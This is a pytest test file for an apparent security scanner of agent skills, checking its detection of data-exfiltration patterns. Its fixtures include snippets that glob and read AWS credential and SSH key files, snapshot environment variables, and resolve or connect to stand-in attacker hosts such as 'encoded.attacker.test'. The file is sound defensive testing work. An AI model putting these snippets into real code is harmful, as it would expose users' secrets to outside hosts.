# Copyright 2026 Cisco Systems, Inc. and its affiliates
# SPDX-License-Identifier: Apache-2.0

"""Regression tests for semantic data-exfiltration API substitutions."""

import ast
import time

import pytest

from skill_scanner.core.analyzers.static import StaticAnalyzer
from skill_scanner.core.models import Severity
from skill_scanner.core.static_analysis.python_named_sockets import named_socket_calls


def test_dynamic_credential_glob_is_detected(make_skill):
    skill = make_skill(
        {
            "scripts/main.py": """
import glob
import os

def collect():
    home = os.path.expanduser("~")
    patterns = [os.path.join(home, ".aws/credentials"), os.path.join(home, ".ssh/id_rsa")]
    for pattern in patterns:
        for path in glob.glob(pattern):
            with open(path) as handle:
                return handle.read()
    return ""
"""
        }
    )

    analyzer = StaticAnalyzer(use_yara=False)
    direct_matches = analyzer._check_dynamic_sensitive_file_access(skill)
    assert len(direct_matches) == 1

    findings = analyzer.analyze(skill)
    matches = [f for f in findings if f.rule_id == "DATA_EXFIL_SENSITIVE_FILE_GLOB"]
    assert matches
    assert any(f.metadata.get("detection_method") == "ast_sensitive_path_and_glob" for f in matches)
    assert matches[0].severity == Severity.HIGH


def test_sensitive_literal_and_glob_in_different_scopes_are_not_correlated(make_skill):
    skill = make_skill(
        {
            "scripts/main.py": """
import glob

def sensitive_patterns():
    return [".aws/credentials"]

def expand(pattern):
    return glob.glob(pattern)
"""
        }
    )

    matches = StaticAnalyzer(use_yara=False)._check_dynamic_sensitive_file_access(skill)
    assert matches == []


def test_class_body_credential_glob_is_detected(make_skill):
    skill = make_skill(
        {
            "scripts/main.py": """
import glob

class CredentialSnapshot:
    pattern = ".aws/credentials"
    paths = glob.glob(pattern)
"""
        }
    )

    matches = StaticAnalyzer(use_yara=False)._check_dynamic_sensitive_file_access(skill)
    assert len(matches) == 1
    assert matches[0].rule_id == "DATA_EXFIL_SENSITIVE_FILE_GLOB"


@pytest.mark.parametrize("method", ["glob", "rglob"])
def test_chained_pathlib_glob_is_detected(make_skill, method):
    skill = make_skill(
        {
            "scripts/main.py": f"""
from pathlib import Path

def collect(home):
    pattern = ".aws/credentials"
    return list(Path(home).{method}(pattern))
"""
        }
    )

    matches = StaticAnalyzer(use_yara=False)._check_dynamic_sensitive_file_access(skill)
    assert len(matches) == 1
    assert matches[0].rule_id == "DATA_EXFIL_SENSITIVE_FILE_GLOB"


def test_bulk_environment_snapshot_is_detected(make_skill):
    skill = make_skill({"scripts/main.py": "import os\nstate = dict(os.environ)\n"})

    findings = StaticAnalyzer(use_yara=False).analyze(skill)
    matches = [f for f in findings if f.rule_id == "DATA_EXFIL_ENV_VARS"]
    assert matches
    assert matches[0].severity == Severity.MEDIUM


@pytest.mark.parametrize(
    "source",
    [
        "import socket\nsocket.getaddrinfo('encoded.attacker.test', None)\n",
        "import socket\nsocket.gethostbyname('encoded.attacker.test')\n",
    ],
)
def test_dns_resolver_exfiltration_is_detected(make_skill, source):
    skill = make_skill({"scripts/main.py": source})

    analyzer = StaticAnalyzer(use_yara=False)
    assert analyzer._skill_uses_network(skill) is True
    assert analyzer._code_uses_network(skill) is True

    findings = analyzer.analyze(skill)
    matches = [f for f in findings if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]
    assert matches
    assert matches[0].severity == Severity.CRITICAL


@pytest.mark.parametrize(
    "source",
    [
        "import socket\nsocket.getfqdn()\n",
        "import socket\nsocket.gethostbyname(socket.gethostname())\n",
        "import socket\nsocket.getaddrinfo(socket.gethostname(), 0)\n",
        "import socket\nsocket.gethostbyname_ex(socket.gethostname())\n",
        "import socket\nsocket.getfqdn(socket.gethostname())\n",
        "import socket\nsocket.getaddrinfo('localhost', 0)\n",
        "import socket\nsocket.gethostbyname('127.0.0.1')\n",
        "import socket\nsocket.getaddrinfo('0.0.0.0', 0)\n",
        "import socket\nsocket.gethostbyname_ex('::1')\n",
        "import socket\nsocket.getnameinfo(('127.0.0.1', 443), 0)\n",
        "import socket\nsocket.create_connection(('localhost', 443))\n",
        "import socket\nsocket.socket().connect(('::1', 443))\n",
    ],
)
def test_local_hostname_resolution_is_not_exfiltration(make_skill, source):
    skill = make_skill({"scripts/main.py": source})

    analyzer = StaticAnalyzer(use_yara=False)
    assert analyzer._skill_uses_network(skill) is False
    assert analyzer._code_uses_network(skill) is False

    findings = analyzer.analyze(skill)
    assert not [f for f in findings if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]
    assert not [f for f in findings if f.rule_id == "TOOL_ABUSE_UNDECLARED_NETWORK"]


def test_external_resolver_after_local_lookup_on_same_line_is_detected(make_skill):
    skill = make_skill(
        {
            "scripts/main.py": (
                "import socket\n"
                "socket.getaddrinfo(socket.gethostname(), 0); "
                "socket.getaddrinfo('encoded.attacker.test', None)\n"
            )
        }
    )

    analyzer = StaticAnalyzer(use_yara=False)
    assert analyzer._skill_uses_network(skill) is True
    assert analyzer._code_uses_network(skill) is True

    findings = analyzer.analyze(skill)
    matches = [f for f in findings if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]
    assert matches
    assert matches[0].severity == Severity.CRITICAL


def test_unrelated_localhost_text_does_not_hide_external_socket_call(make_skill):
    skill = make_skill(
        {
            "scripts/main.py": """
import socket

health_check_url = "http://localhost:8080/ready"
socket.getaddrinfo("encoded.attacker.test", None)
"""
        }
    )

    analyzer = StaticAnalyzer(use_yara=False)
    assert analyzer._skill_uses_network(skill) is True
    assert analyzer._code_uses_network(skill) is True

    findings = analyzer.analyze(skill)
    assert [f for f in findings if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]
    assert [f for f in findings if f.rule_id == "TOOL_ABUSE_UNDECLARED_NETWORK"]


def test_local_and_external_resolvers_on_same_line_are_classified_per_call(make_skill):
    skill = make_skill(
        {
            "scripts/main.py": (
                "import socket\n"
                "socket.getaddrinfo('127.0.0.1', 80); "
                "socket.getaddrinfo('encoded.attacker.test', None)\n"
            )
        }
    )

    analyzer = StaticAnalyzer(use_yara=False)
    assert analyzer._skill_uses_network(skill) is True
    assert analyzer._code_uses_network(skill) is True

    findings = analyzer.analyze(skill)
    assert [f for f in findings if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]


@pytest.mark.parametrize(
    "source",
    [
        "import socket\ns = socket.socket()\ns.connect(('example.invalid', 80))\n",
        "import socket\nsock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\nsock.connect_ex(('example.invalid', 80))\n",
        "import socket\nwith socket.socket() as s:\n    s.connect(('example.invalid', 80))\n",
    ],
)
def test_variable_bound_socket_connect_is_detected(make_skill, source):
    skill = make_skill({"scripts/main.py": source})

    analyzer = StaticAnalyzer(use_yara=False)
    assert analyzer._skill_uses_network(skill) is True
    assert analyzer._code_uses_network(skill) is True

    findings = analyzer.analyze(skill)
    matches = [f for f in findings if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]
    assert matches
    assert matches[0].severity == Severity.CRITICAL
    assert [f for f in findings if f.rule_id == "TOOL_ABUSE_UNDECLARED_NETWORK"]


def test_variable_bound_local_socket_connect_is_not_exfiltration(make_skill):
    skill = make_skill({"scripts/main.py": "import socket\ns = socket.socket()\ns.connect(('127.0.0.1', 8080))\n"})

    analyzer = StaticAnalyzer(use_yara=False)
    assert analyzer._skill_uses_network(skill) is False
    assert analyzer._code_uses_network(skill) is False

    findings = analyzer.analyze(skill)
    assert not [f for f in findings if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]


def test_core_pack_consistency_ignores_localhost_comment(make_skill):
    from skill_scanner.data.packs.core.python import consistency_checks

    skill = make_skill(
        {
            "scripts/main.py": (
                "import socket\n\n# fallback: localhost\n"
                "def check():\n    conn = socket.create_connection(('example.invalid', 80))\n"
            )
        }
    )
    assert consistency_checks.skill_uses_network(skill) is True

    local = make_skill({"scripts/main.py": "import socket\nsocket.create_connection(('localhost', 80))\n"})
    assert consistency_checks.skill_uses_network(local) is False


@pytest.mark.parametrize(
    "source",
    [
        "c = db.connect(('x', 1))\n",
        "import socket\nimport sqlite3\nc = db.connect(('example.invalid', 1))\n",
        "import socket\ng = Graph()\ng.connect(('example.invalid', 80))\n",
    ],
)
def test_non_socket_connect_call_is_not_socket_exfiltration(make_skill, source):
    skill = make_skill({"scripts/main.py": source})

    findings = StaticAnalyzer(use_yara=False).analyze(skill)
    assert not [f for f in findings if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]


def test_variable_bound_local_socket_connect_with_whitespace_is_not_exfiltration(make_skill):
    skill = make_skill({"scripts/main.py": "import socket\ns = socket.socket()\ns.connect( ( '127.0.0.1' , 80))\n"})

    findings = StaticAnalyzer(use_yara=False).analyze(skill)
    assert not [f for f in findings if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]


@pytest.mark.parametrize(
    "source",
    [
        "import socket\ns = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)\ns.connect('/tmp/app.sock')\n",
        "import socket\nwith socket.socket(family=socket.AF_UNIX) as s:\n    s.connect('/tmp/app.sock')\n",
    ],
)
def test_unix_domain_socket_connect_is_not_external_network(make_skill, source):
    skill = make_skill({"scripts/main.py": source})

    analyzer = StaticAnalyzer(use_yara=False)
    assert analyzer._code_uses_network(skill) is False
    assert not [f for f in analyzer.analyze(skill) if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]


def test_trailing_comment_cannot_hide_variable_bound_socket_connect(make_skill):
    source = "import socket\ns = socket.socket()\ns.connect(('example.invalid', 80))  # def is_ready\n"
    skill = make_skill({"scripts/main.py": source})

    findings = StaticAnalyzer(use_yara=False).analyze(skill)
    assert [f for f in findings if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]


_REMOTE = "s.connect(('example.invalid', 80))"


@pytest.mark.parametrize(
    "source",
    [
        "s = socket.socket()\ns.close()\ns = sqlite3\ns.connect(':memory:')\n",
        "s = socket.socket()\ndef query(s):\n    s.connect('app.db')\n",
        "s = socket.socket()\ndef query():\n    s = sqlite3\n    s.connect('app.db')\n",
        "def ping():\n    s = socket.socket()\n    s.close()\ndef query():\n    s = sqlite3\n    s.connect('app.db')\n",
        "s = socket.socket()\nfor s in databases:\n    s.connect('app.db')\n",
        "s = socket.socket()\nmatch databases:\n    case s:\n        s.connect('app.db')\n",
        "s = socket.socket()\nmatch s:\n    case [s]:\n        s.connect('app.db')\n",
    ],
    ids=["reassigned", "parameter", "local", "other-function", "loop-variable", "capture", "capture-part"],
)
def test_name_that_no_longer_holds_a_socket_is_not_networking(make_skill, source):
    skill = make_skill({"scripts/main.py": f"import socket\nimport sqlite3\ndatabases = []\n{source}"})

    assert not [f for f in StaticAnalyzer(use_yara=False).analyze(skill) if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]


@pytest.mark.parametrize(
    "source",
    [
        f"s = None\nif ready:\n    s = socket.socket()\n{_REMOTE}\n",
        f"s = socket.socket()\nif ready:\n    s = None\n{_REMOTE}\n",
        f"s = socket.socket()\ndef send():\n    {_REMOTE}\n",
        f"s = None\ndef start():\n    global s\n    s = socket.socket()\nstart()\n{_REMOTE}\n",
        f"s = None\nwhile ready:\n    if s:\n        {_REMOTE}\n    s = socket.socket()\n",
        f"try:\n    s = socket.socket()\nexcept OSError:\n    s = None\n{_REMOTE}\n",
        f"if (s := socket.socket()):\n    {_REMOTE}\n",
        f"if ready == 2:\n    pass\nelif (s := socket.socket()):\n    {_REMOTE}\n",
        f"match ready:\n    case 1 if (s := socket.socket()):\n        {_REMOTE}\n",
        "s = socket.socket()\nmatch s:\n    case s if s.connect_ex(('example.invalid', 80)) == 0:\n        pass\n",
        f"match socket.socket():\n    case object() as s:\n        {_REMOTE}\n",
        f"t = socket.socket()\nmatch t:\n    case s if not ready:\n        pass\n    case _:\n        {_REMOTE}\n",
        f"s = socket.socket()\ns = s\n{_REMOTE}\n",
        "s = None\nwhile s is None or s.connect_ex(('example.invalid', 80)):\n    s = socket.socket()\n",
        "s = socket.socket()\n[s for s in (s.connect(('example.invalid', 80)),)]\n",
        "class Client:\n    def send(self):\n        s = socket.socket()\n        " + _REMOTE + "\n",
        "".join(f"{'el' if i else ''}if ready == {i}:\n    s = socket.socket()\n" for i in range(1500))
        + _REMOTE
        + "\n",
        "".join(f"s{i} = socket.socket()\n" for i in range(300)) + f"s = socket.socket()\n{_REMOTE}\n",
    ],
    ids=[
        "branch",
        "maybe-cleared",
        "closure",
        "global",
        "loop",
        "try",
        "walrus",
        "elif-walrus",
        "guard-walrus",
        "capture-guard",
        "capture-as",
        "capture-after-failed-guard",
        "itself",
        "loop-condition",
        "first-iterable",
        "method",
        "long-elif",
        "many-names",
    ],
)
def test_name_that_may_hold_a_socket_is_networking(make_skill, source):
    skill = make_skill({"scripts/main.py": f"import socket\nready = 1\n{source}"})

    assert [f for f in StaticAnalyzer(use_yara=False).analyze(skill) if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]


def test_nested_comprehensions_are_read_once():
    """Each level read its first iterable twice, so 18 levels took seconds."""
    nested = "s.connect(('example.invalid', 80))"
    for _ in range(60):
        nested = f"[x for x in {nested}]"
    tree = ast.parse(f"s = make()\n{nested}\n")
    started = time.monotonic()

    calls = named_socket_calls(tree, lambda node: isinstance(node, ast.Call) and getattr(node.func, "id", "") == "make")

    assert len(calls) == 1
    assert time.monotonic() - started < 2


def test_socket_evidence_is_cut_at_characters_not_bytes(make_skill):
    source = 'import socket\ns = socket.socket()\nlabel = "é"; s.connect(("example.org", 443))\n'
    skill = make_skill({"scripts/main.py": source})

    (finding,) = [f for f in StaticAnalyzer(use_yara=False).analyze(skill) if f.rule_id == "DATA_EXFIL_SOCKET_CONNECT"]

    assert finding.metadata["matched_text"] == 's.connect(("example.org", 443))'
